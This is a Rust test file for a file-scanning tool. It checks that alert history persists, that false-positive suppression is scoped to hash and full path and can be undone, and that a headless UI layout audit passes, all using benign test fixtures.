fn p1_3_persistent_alert_history_verdict_kinds_and_scoped_false_positive_recovery() {
    let root = fresh_temp_dir("p1_3_alerts");
    let data = root.join("data");
    let dir_a = root.join("dir_a");
    let dir_b = root.join("dir_b");
    let dir_clean = root.join("dir_clean");
    fs::create_dir_all(&data).unwrap();
    fs::create_dir_all(&dir_a).unwrap();
    fs::create_dir_all(&dir_b).unwrap();
    fs::create_dir_all(&dir_clean).unwrap();

    let payload = b"rustyscan-v331-alert-history-and-scoped-fp";
    let sha = hex::encode(Sha256::digest(payload));
    scan_core::import_signature_list(&data, &format!("{sha}:*:ScopedFpTestRule")).unwrap();

    let file_a = dir_a.join("sample.txt");
    let file_b = dir_b.join("sample.txt");
    fs::write(&file_a, payload).unwrap();
    fs::write(&file_b, payload).unwrap();
    fs::write(dir_clean.join("innocent.txt"), b"totally clean").unwrap();

    let ctx = enable_isolated_agent(&data);

    // 1. Scan dir_a -> 1 finding with verdict_kind="signature_match" and why_flagged
    let s1 = execute_command(
        &ctx,
        "scan.start",
        &json!({"path": dir_a.to_str().unwrap()}),
    );
    assert!(s1.ok);
    let sum1 = s1.data.unwrap()["summary"].clone();
    assert_eq!(sum1["matches"].as_u64(), Some(1));
    assert_eq!(
        sum1["findings"][0]["verdict_kind"].as_str(),
        Some("signature_match")
    );
    assert!(!sum1["findings"][0]["why_flagged"]
        .as_str()
        .unwrap_or("")
        .is_empty());

    // 2. Scan completely unrelated clean directory -> alerts.list MUST still preserve dir_a in historical_alerts!
    let s_clean = execute_command(
        &ctx,
        "scan.start",
        &json!({"path": dir_clean.to_str().unwrap()}),
    );
    assert!(s_clean.ok);
    assert_eq!(
        s_clean.data.unwrap()["summary"]["matches"].as_u64(),
        Some(0)
    );

    let al = execute_command(&ctx, "alerts.list", &json!({}));
    assert!(al.ok);
    let ald = al.data.unwrap();
    assert_eq!(ald["latest_count"].as_u64(), Some(0));
    assert!(
        ald["historical_count"].as_u64().unwrap() >= 1,
        "Unrelated empty scan must NEVER wipe prior findings from historical_alerts: {ald}"
    );

    // 3. False-positive marking rejects bare filename (without full path)
    let bad_fp = execute_command(
        &ctx,
        "alerts.mark_false_positive",
        &json!({"sha256": sha, "path": "sample.txt", "reason": "bare name should fail"}),
    );
    assert!(
        !bad_fp.ok,
        "Bare filename without full path must be rejected for false-positive suppression"
    );

    // 4. Mark exact (sha256 + file_a full path) as false positive
    let ok_fp = execute_command(
        &ctx,
        "alerts.mark_false_positive",
        &json!({"sha256": sha, "path": file_a.to_str().unwrap(), "reason": "Reviewed harmless test fixture"}),
    );
    assert!(ok_fp.ok, "mark_false_positive failed: {:?}", ok_fp.error);

    // Scanning dir_a now suppresses file_a, BUT scanning dir_b (same hash, different path!) STILL flags!
    let s_a_sup = execute_command(
        &ctx,
        "scan.start",
        &json!({"path": dir_a.to_str().unwrap()}),
    );
    assert_eq!(
        s_a_sup.data.unwrap()["summary"]["matches"].as_u64(),
        Some(0),
        "Exact (sha256 + path) must be suppressed"
    );
    let s_b_still = execute_command(
        &ctx,
        "scan.start",
        &json!({"path": dir_b.to_str().unwrap()}),
    );
    assert_eq!(
        s_b_still.data.unwrap()["summary"]["matches"].as_u64(),
        Some(1),
        "Same hash at a DIFFERENT path must NOT be suppressed!"
    );

    // 5. Undo false-positive suppression -> scanning dir_a immediately detects again!
    let undo_fp = execute_command(
        &ctx,
        "alerts.undo_false_positive",
        &json!({"sha256": sha, "path": file_a.to_str().unwrap()}),
    );
    assert!(undo_fp.ok);
    let s_a_restored = execute_command(
        &ctx,
        "scan.start",
        &json!({"path": dir_a.to_str().unwrap()}),
    );
    assert_eq!(
        s_a_restored.data.unwrap()["summary"]["matches"].as_u64(),
        Some(1),
        "Undoing scoped false positive must restore detection immediately"
    );

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn p1_4_offscreen_layout_audit_real_settings_focus_accessibility_and_limitations() {
    let root = fresh_temp_dir("p1_4_layout");
    let data = root.join("data");
    fs::create_dir_all(&data).unwrap();
    let ctx = enable_isolated_agent(&data);

    let resp = execute_command(&ctx, "ui.layout_audit", &json!({"quick": true}));
    assert!(resp.ok, "ui.layout_audit failed: {:?}", resp.error);
    let d = resp.data.unwrap();
    assert_eq!(d["passed"].as_bool(), Some(true));
    assert_eq!(d["windows_created"].as_u64(), Some(0));
    assert_eq!(d["screenshots_taken"].as_u64(), Some(0));
    assert_eq!(d["settings_effects"]["passed"].as_bool(), Some(true));
    assert_eq!(
        d["settings_effects"]["density_reduces_row_height"].as_bool(),
        Some(true)
    );
    assert_eq!(
        d["settings_effects"]["advanced_columns_toggle_works"].as_bool(),
        Some(true)
    );
    assert_eq!(
        d["settings_effects"]["table_page_size_works"].as_bool(),
        Some(true)
    );
    assert_eq!(
        d["settings_effects"]["scroll_200_rows_reachable"].as_bool(),
        Some(true)
    );
    assert_eq!(
        d["settings_effects"]["human_approval_dialog_checked"].as_bool(),
        Some(true)
    );
    assert!(!d["tested_invariants"].as_array().unwrap().is_empty());
    assert!(!d["headless_limitations"].as_array().unwrap().is_empty());

    let _ = fs::remove_dir_all(&root);
}
